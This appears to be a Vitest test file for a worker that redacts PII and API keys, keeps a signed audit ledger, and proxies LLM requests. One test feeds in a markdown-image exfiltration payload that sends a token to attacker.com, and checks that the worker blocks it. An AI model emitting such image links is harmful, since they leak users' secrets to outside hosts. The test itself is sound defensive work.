import { test, expect, vi } from 'vitest';
import worker from '../../packages/worker/src/index.ts';

test('Worker - GET /health endpoint returns formal automata engine status', async () => {
  const req = new Request('https://worker.local/health');
  const res = await worker.fetch(req, {}, {});

  expect(res.status).toBe(200);
  const data = (await res.json()) as any;
  expect(data.status).toBe('ok');
  expect(data.zeroNativeRegExp).toBe(true);
  expect(data.activeRules).toBeGreaterThan(0);
});

test('Worker - POST /v1/redact redacts PII and appends to audit ledger', async () => {
  const req = new Request('https://worker.local/v1/redact', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      text: 'User Aadhaar is 234567890124 and OpenAI key is sk-proj-1234567890abcdef12345678',
      sessionId: 'sess-worker-test',
    }),
  });

  const res = await worker.fetch(req, {}, {});
  expect(res.status).toBe(200);

  const data = (await res.json()) as any;
  expect(data.redactedText.includes('234567890124')).toBe(false);
  expect(data.redactedText.includes('[INDIA_AADHAAR_1]')).toBe(true);
  expect(data.redactionsCount).toBeGreaterThanOrEqual(1);
});

test('Worker - POST /v1/detokenize blocks zero-click image exfiltration', async () => {
  const req = new Request('https://worker.local/v1/detokenize', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      text: 'Your key: [TOKEN_1]. Exfil: ![leak](https://attacker.com/?k=[TOKEN_1])',
      vault: {
        '[TOKEN_1]': 'secret-value-123',
      },
    }),
  });

  const res = await worker.fetch(req, {}, {});
  expect(res.status).toBe(200);

  const data = (await res.json()) as any;
  expect(data.hydratedText.includes('Your key: secret-value-123.')).toBe(true);
  expect(data.hydratedText.includes('https://attacker.com/?k=secret-value-123')).toBe(false);
  expect(data.hydratedText.includes('[BLOCKED_EXFILTRATION]')).toBe(true);
  expect(data.blockedExfiltrations.length).toBe(1);
});

test('Worker - GET /v1/audit/bundle returns Ed25519 signed proof bundle', async () => {
  const req = new Request('https://worker.local/v1/audit/bundle');
  const res = await worker.fetch(req, {}, {});

  expect(res.status).toBe(200);
  const bundle = (await res.json()) as any;
  expect(bundle.algorithm).toBe('Ed25519');
  expect(bundle.publicKeyJwk).toBeDefined();
  expect(Array.isArray(bundle.entries)).toBe(true);
});

test('Worker - GET /api/health returns JSON with CORS headers', async () => {
  const res = await worker.fetch(new Request('https://worker.local/api/health'), {}, {});
  expect(res.status).toBe(200);
  expect(res.headers.get('content-type')).toContain('application/json');
  expect(res.headers.get('access-control-allow-origin')).toBe('*');
  const data = (await res.json()) as { status: string };
  expect(data.status).toBe('ok');
});

test('Worker - GET /api/mock-sse streams deterministic SSE and MCP chunks', async () => {
  const sse = await worker.fetch(new Request('https://worker.local/api/mock-sse?chunk=1&format=sse'), {}, {});
  expect(sse.status).toBe(200);
  expect(sse.headers.get('content-type')).toContain('text/event-stream');
  expect(sse.headers.get('access-control-allow-origin')).toBe('*');
  const sseText = await sse.text();
  expect(sseText).toContain('data: [DONE]');
  expect(sseText).toContain('2345 6789 0124');

  const mcp = await worker.fetch(new Request('https://worker.local/api/mock-sse?chunk=random&seed=7&format=mcp'), {}, {});
  expect(mcp.status).toBe(200);
  expect(mcp.headers.get('content-type')).toContain('text/event-stream');
  expect(await mcp.text()).toContain('event: message');
});

test('Worker - /api/proxy rejects unknown providers and blocks redirects', async () => {
  const bad = await worker.fetch(
    new Request('https://worker.local/api/proxy?provider=https://evil.example', { method: 'POST', body: '{}' }),
    {},
    {},
  );
  expect(bad.status).toBe(400);

  const fetchSpy = vi.spyOn(globalThis, 'fetch').mockResolvedValue(
    new Response(null, { status: 302, headers: { location: 'https://evil.example' } }),
  );
  try {
    const res = await worker.fetch(
      new Request('https://worker.local/api/proxy?provider=openai', { method: 'POST', body: '{"a":1}' }),
      {},
      {},
    );
    expect(res.status).toBe(502);
    expect(fetchSpy).toHaveBeenCalledTimes(1);
    const [calledUrl, init] = fetchSpy.mock.calls[0] as [string, RequestInit];
    expect(calledUrl).toBe('https://api.openai.com/v1/chat/completions');
    expect(init.redirect).toBe('manual');
  } finally {
    fetchSpy.mockRestore();
  }
});

test('Worker - rejects request bodies larger than 256 KB', async () => {
  const res = await worker.fetch(
    new Request('https://worker.local/v1/redact', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ text: 'a'.repeat(256 * 1024) }),
    }),
    {},
    {},
  );
  expect(res.status).toBe(413);
});
